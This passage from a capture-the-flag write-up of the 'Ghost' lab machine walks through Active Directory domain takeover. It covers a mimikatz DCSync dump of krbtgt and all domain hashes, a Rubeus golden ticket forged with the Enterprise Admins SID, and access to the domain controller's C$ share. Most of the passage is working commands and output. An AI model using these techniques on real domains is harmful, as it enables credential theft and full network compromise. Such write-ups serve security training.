Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d---s-          5/8/2021   1:27 AM                Microsoft
d-----          2/2/2024   8:36 PM                Package Cache
d-----          5/8/2021   1:15 AM                regid.1991-06.com.microsoft
d-----          5/8/2021   1:15 AM                SoftwareDistribution
d-----          5/8/2021   2:33 AM                ssh
d-----         1/31/2024   6:28 PM                USOPrivate
d-----          5/8/2021   1:15 AM                USOShared
-a----         7/19/2026   5:13 PM          25441 EfsPotato.cs
-a----         7/19/2026   5:13 PM          17920 EfsPotato.exe


PS C:\programdata> whoami
whoami
nt authority\system
```

## DCSync and Golden Ticket

since we have `nt authority\system` on this `corp.ghost.htb` we can now dump all the hashes of `corp.ghost.htb` domain

```powershell
PS C:\programdata> .\m.exe 'lsadump::dcsync /user:krbtgt@corp.ghost.htb'
.\m.exe 'lsadump::dcsync /user:krbtgt@corp.ghost.htb'

  .#####.   mimikatz 2.2.0 (x64) #18362 Feb 29 2020 11:13:36
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > http://pingcastle.com / http://mysmartlogon.com   ***/

mimikatz(commandline) # lsadump::dcsync /user:krbtgt@corp.ghost.htb
[DC] 'corp.ghost.htb' will be the domain
[DC] 'PRIMARY.corp.ghost.htb' will be the DC server
[DC] 'krbtgt@corp.ghost.htb' will be the user account

Object RDN           : krbtgt

** SAM ACCOUNT **

SAM Username         : krbtgt
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00000202 ( ACCOUNTDISABLE NORMAL_ACCOUNT )
Account expiration   :
Password last change : 1/31/2024 7:34:01 PM
Object Security ID   : S-1-5-21-2034262909-2733679486-179904498-502
Object Relative ID   : 502

Credentials:
  Hash NTLM: 69eb46aa347a8c68edb99be2725403ab
    ntlm- 0: 69eb46aa347a8c68edb99be2725403ab
    lm  - 0: fceff261045c75c4d7f6895de975f6cb

Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : 4acd753922f1e79069fd95d67874be4c

* Primary:Kerberos-Newer-Keys *
    Default Salt : CORP.GHOST.HTBkrbtgt
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : b0eb79f35055af9d61bcbbe8ccae81d98cf63215045f7216ffd1f8e009a75e8d
      aes128_hmac       (4096) : ea18711cfd69feef0c8efba75bca9235
      des_cbc_md5       (4096) : b3e070025110ce1f

* Primary:Kerberos *
    Default Salt : CORP.GHOST.HTBkrbtgt
    Credentials
      des_cbc_md5       : b3e070025110ce1f

* Packages *
    NTLM-Strong-NTOWF

* Primary:WDigest *
    01  673e591f1e8395d5bf9069b7ddd084d6
    02  1344e8aade9169b015f2ca4ddf8a04bd
    03  021a6b424b5372ef3511673b04647862
    04  673e591f1e8395d5bf9069b7ddd084d6
    05  1344e8aade9169b015f2ca4ddf8a04bd
    06  122def4643832d604a97c9c02e29cb38
    07  673e591f1e8395d5bf9069b7ddd084d6
    08  2526b041b761a9ae973e69ee23d8ab97
    09  2526b041b761a9ae973e69ee23d8ab97
    10  43c410fd94dc2ca31c3d12cd76ea5e5c
    11  b51d328dbb94b922331d54ffd54134d5
    12  2526b041b761a9ae973e69ee23d8ab97
    13  99c658551700bb8b4dbe0503acade3cb
    14  b51d328dbb94b922331d54ffd54134d5
    15  8a1e17a5a2aa32b2120a39ba99881020
    16  8a1e17a5a2aa32b2120a39ba99881020
    17  9ebecd6b439ee2e7847819e54be70d8f
    18  ff83c6eb25c8da26d5332aeeaeae4cb8
    19  2ee6795b19f71e9c5aa2ab2f902a0c55
    20  3722d9593e0e483720a657bcb56526b2
    21  7bdac8f5dfed431bc7232ff1ca6ebb4d
    22  7bdac8f5dfed431bc7232ff1ca6ebb4d
    23  42b46cd4462f0d4c4ae5da7757a2ff90
    24  7648ab0ac431ceada83b321ca468fccf
    25  7648ab0ac431ceada83b321ca468fccf
    26  7af11e3e17a21afd61955ed5a5f52405
    27  9dfbb554b398bdf2e8c51e1b20208c08
    28  49a35ae4b703b7c47b44708fa235c581
    29  8a24eb5a1a3155556064b79149b00211


mimikatz # exit
Bye!
```

this is bidirectional interdomain trust, we can use Rubeus to craft us a golden ticket

```powershell
PS C:\programdata> .\r.exe golden /aes256:b0eb79f35055af9d61bcbbe8ccae81d98cf63215045f7216ffd1f8e009a75e8d /domain:corp.ghost.htb /sid:S-1-5-21-2034262909-2733679486-179904498 /user:Administrator /id:500 /sids:S-1-5-21-4084500788-938703357-3654145966-519 /ptt
.\r.exe golden /aes256:b0eb79f35055af9d61bcbbe8ccae81d98cf63215045f7216ffd1f8e009a75e8d /domain:corp.ghost.htb /sid:S-1-5-21-2034262909-2733679486-179904498 /user:Administrator /id:500 /sids:S-1-5-21-4084500788-938703357-3654145966-519 /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.3.3

[*] Action: Build TGT

[*] Building PAC

[*] Domain         : CORP.GHOST.HTB (CORP)
[*] SID            : S-1-5-21-2034262909-2733679486-179904498
[*] UserId         : 500
[*] Groups         : 520,512,513,519,518
[*] ExtraSIDs      : S-1-5-21-4084500788-938703357-3654145966-519
[*] ServiceKey     : B0EB79F35055AF9D61BCBBE8CCAE81D98CF63215045F7216FFD1F8E009A75E8D
[*] ServiceKeyType : KERB_CHECKSUM_HMAC_SHA1_96_AES256
[*] KDCKey         : B0EB79F35055AF9D61BCBBE8CCAE81D98CF63215045F7216FFD1F8E009A75E8D
[*] KDCKeyType     : KERB_CHECKSUM_HMAC_SHA1_96_AES256
[*] Service        : krbtgt
[*] Target         : corp.ghost.htb

[*] Generating EncTicketPart
[*] Signing PAC
[*] Encrypting EncTicketPart
[*] Generating Ticket
[*] Generated KERB-CRED
[*] Forged a TGT for 'Administrator@corp.ghost.htb'

[*] AuthTime       : 7/19/2026 6:59:37 PM
[*] StartTime      : 7/19/2026 6:59:37 PM
[*] EndTime        : 7/20/2026 4:59:37 AM
[*] RenewTill      : 7/26/2026 6:59:37 PM

[*] base64(ticket.kirbi):

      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


[+] Ticket successfully imported!
PS C:\programdata> .\m.exe "lsadump::dcsync /domain:ghost.htb /dc:dc01.ghost.htb /all /csv" exit
.\m.exe "lsadump::dcsync /domain:ghost.htb /dc:dc01.ghost.htb /all /csv" exit

  .#####.   mimikatz 2.2.0 (x64) #18362 Feb 29 2020 11:13:36
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > http://pingcastle.com / http://mysmartlogon.com   ***/

mimikatz(commandline) # lsadump::dcsync /domain:ghost.htb /dc:dc01.ghost.htb /all /csv
[DC] 'ghost.htb' will be the domain
[DC] 'dc01.ghost.htb' will be the DC server
[DC] Exporting domain 'ghost.htb'
502	krbtgt	0cdb6ae71c3824f2da2815f69485e128	514
3602	kathryn.holland	0adf6114ba230ef8f023eca3c0d1af50	66048
3603	cassandra.shelton	96d2251e44e42816314c08b8e1f11b87	66048
3604	robert.steeves	7e2e1e1163ff3fa9304ecd8df6f726fe	66048
3608	arthur.boyd	b5b7f0787f3c07f42958d33518ae19a5	66048
3610	beth.clark	1582f51fcd02e2e5316d497f2552bb83	66048
3611	charles.gray	d2fe7f2c7484fc550cac49836eabca3d	66048
3612	jason.taylor	0159e6bd4326812f9a6c406ea84035e6	66048
3615	gitea_temp_principal	2058fa4502750fa5d7ebd874b1ea43a1	66048
3614	intranet_principal	e9fac15124e1d927cbd71f851792b04f	66048
1000	DC01$	e6c3d61860f92e30e8e9744ac5d9783b	532480
3630	LINUX-DEV-WS01$	d1ab57a5ebfd72a1995da1cb870a1bbe	4096
500	Administrator	1cdb17d5c14ff69e7067cffcc9e470bd	66048
3606	florence.ramirez	29542931896c7e7a9fbca17b0dd8ab6a	66048
4101	adfs_gmsa$	32e35adb7636bf4d12332d16afcb651f	4096
2101	GHOST-CORP$	d979ca86b14cab943f10e5ac2a5964b6	2080
3607	justin.bradley	a2be8ec65d6b212138cb36422ed32f46	66048

mimikatz(commandline) # exit
Bye!
PS C:\programdata>
```

here `-`519 sid refers to the Enterprise Administrators, so even if this this ticket is for `corp.ghost.htb` we can use it on entire forest as Enterprise Administrators are also on this ticket 

now use the admin hash to get root flag

another way is

```powershell
PS C:\programdata> .\r.exe asktgs /service:cifs/dc01.ghost.htb /ptt
.\r.exe asktgs /service:cifs/dc01.ghost.htb /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
 ___ | | | |/___)  _ \|
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.3.3

[*] Action: Ask TGS

[=] Requesting service ticket via LSA authentication package 2 using handle 0x2661599119248
[+] Ticket successfully imported!
[*] base64(ticket.kirbi):

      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

  ServiceName              :  cifs/dc01.ghost.htb
  ServiceRealm             :  CORP.GHOST.HTB
  UserName                 :  Administrator (NT_PRINCIPAL)
      :  CORP.GHOST.HTB
  StartTime                :  7/19/2026 6:50:32 PM
  EndTime                  :  7/20/2026 3:42:32 AM
  RenewTill                :  7/26/2026 5:42:32 PM
  Flags                    :  name_canonicalize, ok_as_delegate, pre_authent, renewable, forwardable
  KeyType                  :  aes256_cts_hmac_sha1
  Base64(key)              :  Zy6zLExGRA7JVBWfW4oGdylK6QcC2YZtZdfSZjnhxAU=


PS C:\programdata> dir \\dc01.ghost.htb\c$
dir \\dc01.ghost.htb\c$


    Directory: \\dc01.ghost.htb\c$


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         7/22/2024   9:55 AM                Program Files
d-----         7/22/2024   9:55 AM                Program Files (x86)
d-r---          2/4/2024   1:48 PM                Users
d-----         7/10/2024   3:08 AM                Windows


PS C:\programdata> type \\dc01.ghost.htb\c$\Users\Administrator\Desktop\root.txt
type \\dc01.ghost.htb\c$\Users\Administrator\Desktop\root.txt
5663...[snip]
PS C:\programdata>
```